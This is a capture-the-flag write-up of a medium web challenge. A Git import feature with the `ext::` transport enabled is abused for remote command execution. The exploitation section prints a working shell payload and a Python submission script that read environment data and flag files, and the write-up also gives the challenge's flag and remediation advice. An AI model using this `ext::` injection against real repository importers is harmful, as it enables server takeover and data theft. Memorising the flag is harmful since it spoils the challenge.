
# FileBandit — Writeup

**Category:** Web  
**Difficulty:** Medium  
**Target:** `https://984aaf3f-8469-filebandit-648e5.mystery-challenges.webverselabs-pro.com/`  
**Flag:** `WEBVERSE{9884b130f72e0665f417b78295fb0613}`

## 1. Overview

FileBandit is a file-locker application that supports normal file uploads and importing files directly from Git repositories.

Normal uploads are restricted to five files, with a maximum size of 2 MB per file. However, the newer **Import from repo** feature clones a user-supplied Git repository on the server and packages the cloned directory into a ZIP archive.

The import form mentions support for HTTPS, SSH, and custom mirror transports. This is an important hint because Git supports a special transport mechanism called `ext::`, which can execute an external command as the remote Git server.

The backend explicitly enables this transport, allowing an attacker to execute arbitrary commands on the server through a crafted repository URL.

**Vulnerability Chain:**

1. Identify the backend Git clone command.
2. Discover that the `ext::` transport is explicitly enabled.
3. Abuse Git's external transport to execute shell commands.
4. Create a valid local Git repository containing the target flag.
5. Serve that repository through `git-upload-pack`.
6. Let the application clone and ZIP the repository.
7. Download the generated archive and retrieve the flag.

## 2. Reconnaissance

The application provides an **Import from repo** feature that accepts Git repository URLs.

Importing a normal GitHub repository resulted in a timeout after approximately 25 seconds.

However, the Import log page exposed the backend command:

```python
[
    'git',
    '-c',
    'protocol.ext.allow=always',
    'clone',
    '--depth',
    '1',
    'https://github.com/octocat/Hello-World.git',
    'repo'
]
```

Two important details stood out:

- The user-supplied repository URL is passed directly to `git clone`.
- The backend explicitly sets `protocol.ext.allow=always`.

This configuration enables Git's external transport protocol for user-controlled repository URLs.

## 3. Vulnerability Analysis

### Git ext:: transport

Git supports an external transport mechanism called `ext::`.

It allows a command to act as the remote Git server. For example:

```text
ext::ssh -i key user@host %S repo
```

The external command communicates with Git through standard input and output using the Git smart transport protocol.

The `git-remote-ext` helper supports special substitutions:

| Syntax | Meaning |
|---|---|
| `%` | Literal space inside an argument |
| `%%` | Literal percent character |
| `%s` | Service name |
| `%S` | Service name in Git command form |

Arguments are separated by unescaped spaces. Therefore, spaces inside a shell command can be represented using `%`.

For example:

```text
ext::sh -c echo% pwned% >% /tmp/pwned.txt
```

This causes Git to invoke an external shell command.

Even if Git subsequently reports that it cannot read from the remote repository, the external command may already have executed.

### Root vulnerability

The dangerous configuration is:

```bash
git -c protocol.ext.allow=always clone ...
```

Because the repository URL is controlled by the user, an attacker can provide an `ext::` URL instead of a normal HTTPS or SSH repository URL.

This turns the repository import feature into a server-side command execution primitive.

## 4. Exploitation

### Step 1 — Understand the cleanup behavior

An initial attempt to write the flag directly into the clone destination was unsuccessful.

Two important observations explained why:

- Failed clones caused Git to remove the destination directory.
- The application generated an almost empty ZIP archive of only 22 bytes.

Therefore, simply executing a command during a failed clone was insufficient. The exploit needed to execute commands while ensuring that the Git clone completed successfully.

### Step 2 — Build a valid local Git repository

The solution was to create a separate staging repository at:

```text
/tmp/evil
```

The external command performs the following operations:

1. Collect filesystem and process information.
2. Search for flag-related files.
3. Read likely flag locations.
4. Create a valid Git repository in `/tmp/evil`.
5. Commit the collected files.
6. Start `git-upload-pack` to serve the repository.

The important detail is that the repository must be valid so the application's clone operation succeeds.

### Step 3 — Handle Git environment variables

Git provides environment variables to external transport commands, including:

```text
GIT_DIR
GIT_WORK_TREE
```

These variables can cause nested Git commands to operate on the clone target rather than the intended staging repository.

The payload therefore begins the repository setup with:

```bash
unset GIT_DIR GIT_WORK_TREE
cd /tmp/evil
```

This ensures that the inner Git commands initialize and commit files in `/tmp/evil`.

Another important detail is that diagnostic output must not pollute the Git protocol stream. The payload redirects setup output to files instead of standard output.

### Step 4 — Prepare the command payload

The decoded shell payload:

```bash
rm -rf /tmp/evil
mkdir -p /tmp/evil

pwd >/tmp/evil/info.txt 2>&1
id >>/tmp/evil/info.txt 2>&1
env >>/tmp/evil/info.txt 2>&1

ls -la . >>/tmp/evil/info.txt 2>&1
ls -la / >>/tmp/evil/info.txt 2>&1
ls -la /app >>/tmp/evil/info.txt 2>&1
ls -la /home >>/tmp/evil/info.txt 2>&1
ls -la /tmp >>/tmp/evil/info.txt 2>&1

find / -maxdepth 4 -iname '*flag*' \
  >>/tmp/evil/info.txt 2>/dev/null

cat /flag /flag.txt /app/flag /app/flag.txt \
  >/tmp/evil/cat.txt 2>&1

unset GIT_DIR GIT_WORK_TREE
cd /tmp/evil

git init -q >/tmp/glog 2>&1
git add . >>/tmp/glog 2>&1

git -c user.email=a@a \
    -c user.name=a \
    commit -qm init >>/tmp/glog 2>&1

exec git-upload-pack /tmp/evil
```

The command creates two important files:

- `info.txt` — filesystem, environment, and process information.
- `cat.txt` — output from attempts to read likely flag locations.

### Step 5 — Encode the payload for ext::

Git's external transport syntax uses `%` to represent spaces inside an argument.

The repository URL is constructed as:

```python
repo_url = "ext::sh -c " + decoded.replace(" ", "% ")
```

This allows the shell command to be passed through the `ext::` transport.

### Step 6 — Submit the malicious repository URL

The following Python script submits the crafted URL:

```python
import requests

BASE = "https://984aaf3f-8469-filebandit-648e5.mystery-challenges.webverselabs-pro.com"

decoded = (
    "rm -rf /tmp/evil; mkdir -p /tmp/evil; "
    "pwd >/tmp/evil/info.txt 2>&1; id >>/tmp/evil/info.txt 2>&1; "
    "env >>/tmp/evil/info.txt 2>&1; ls -la . >>/tmp/evil/info.txt 2>&1; "
    "ls -la / >>/tmp/evil/info.txt 2>&1; ls -la /app >>/tmp/evil/info.txt 2>&1; "
    "ls -la /home >>/tmp/evil/info.txt 2>&1; ls -la /tmp >>/tmp/evil/info.txt 2>&1; "
    "find / -maxdepth 4 -iname '*flag*' >>/tmp/evil/info.txt 2>/dev/null; "
    "cat /flag /flag.txt /app/flag /app/flag.txt >/tmp/evil/cat.txt 2>&1; "
    "unset GIT_DIR GIT_WORK_TREE; cd /tmp/evil; "
    "git init -q >/tmp/glog 2>&1; git add . >>/tmp/glog 2>&1; "
    "git -c user.email=a@a -c user.name=a commit -qm init >>/tmp/glog 2>&1; "
    "exec git-upload-pack /tmp/evil"
)

repo_url = "ext::sh -c " + decoded.replace(" ", "% ")

s = requests.Session()
s.get(BASE + "/")

r = s.post(
    BASE + "/import",
    data={"repo_url": repo_url},
    timeout=90
)

print(r.url)
print(s.get(BASE + "/log").text)
```

The import operation completes successfully because the external command eventually starts a valid Git upload-pack service.

The application then clones the staging repository and generates the ZIP archive.

### Step 7 — Download and inspect the generated archive

After the import succeeds, the application redirects to a page containing a generated archive name similar to:

```text
/?m=Imported repository into import-xxxxxxxx.zip
```

The generated archive can be downloaded through the locker interface:

```text
/download/import-xxxxxxxx.zip
```

Extract the archive and inspect:

```text
repo/
├── info.txt
└── cat.txt
```

The file `cat.txt` contains the output of the flag-reading commands.

## 5. Reconnaissance Results

The server-side command execution revealed the following environment:

```text
User: locker
UID: 1130
Working directory: /tmp/fb-import-*
Application directory: /app
```

The filesystem search located:

```text
/flag.txt
```

The contents of `cat.txt` included:

```text
cat: /flag: No such file or directory
WEBVERSE{9884b130f72e0665f417b78295fb0613}
cat: /app/flag: No such file or directory
cat: /app/flag.txt: No such file or directory
```

This confirmed that the flag was stored at `/flag.txt` and was readable by the import process.

## 6. Root Cause

The primary vulnerability was the unsafe use of Git's external transport protocol with a user-controlled repository URL.

The critical configuration was:

```bash
-c protocol.ext.allow=always
```

This explicitly enabled the `ext::` transport, allowing repository URLs to execute arbitrary external commands.

The application also lacked sufficient isolation around the cloning process.

## 7. Remediation

### Restrict Git protocols

Avoid enabling the external transport protocol globally or for user-controlled imports.

A safer configuration is:

```bash
git \
  -c protocol.allow=user \
  -c protocol.https.allow=always \
  -c protocol.ext.allow=never \
  clone --depth 1 "$REPO_URL" repo
```

Only enable the protocols the application genuinely requires.

If local repository imports are not needed, also explicitly disable the `file` protocol.

### Validate repository URLs

- Allowlist HTTPS URLs if SSH and custom transports are unnecessary.
- Reject URLs beginning with command-line option prefixes such as `-`.
- Reject custom transport schemes such as `ext::`.
- Parse and validate the URL before passing it to Git.

### Sandbox the import process

- Run Git under a dedicated low-privilege account.
- Prevent access to application secrets and sensitive filesystem locations.
- Apply strict CPU, memory, disk, and execution-time limits.
- Restrict network egress.
- Use an isolated temporary workspace for each import.
- Avoid exposing detailed backend command logs to users.

## 8. Key Takeaways

- Git repository URLs are not always passive references to remote repositories.
- Git's `ext::` transport can execute external commands.
- Explicitly enabling dangerous Git protocols can turn a repository importer into an RCE vulnerability.
- A successful clone can be abused to preserve command output inside the application's generated archive.
- Server-side Git operations should always use strict protocol allowlists and process isolation.

## 9. Flag

```text
WEBVERSE{9884b130f72e0665f417b78295fb0613}
```
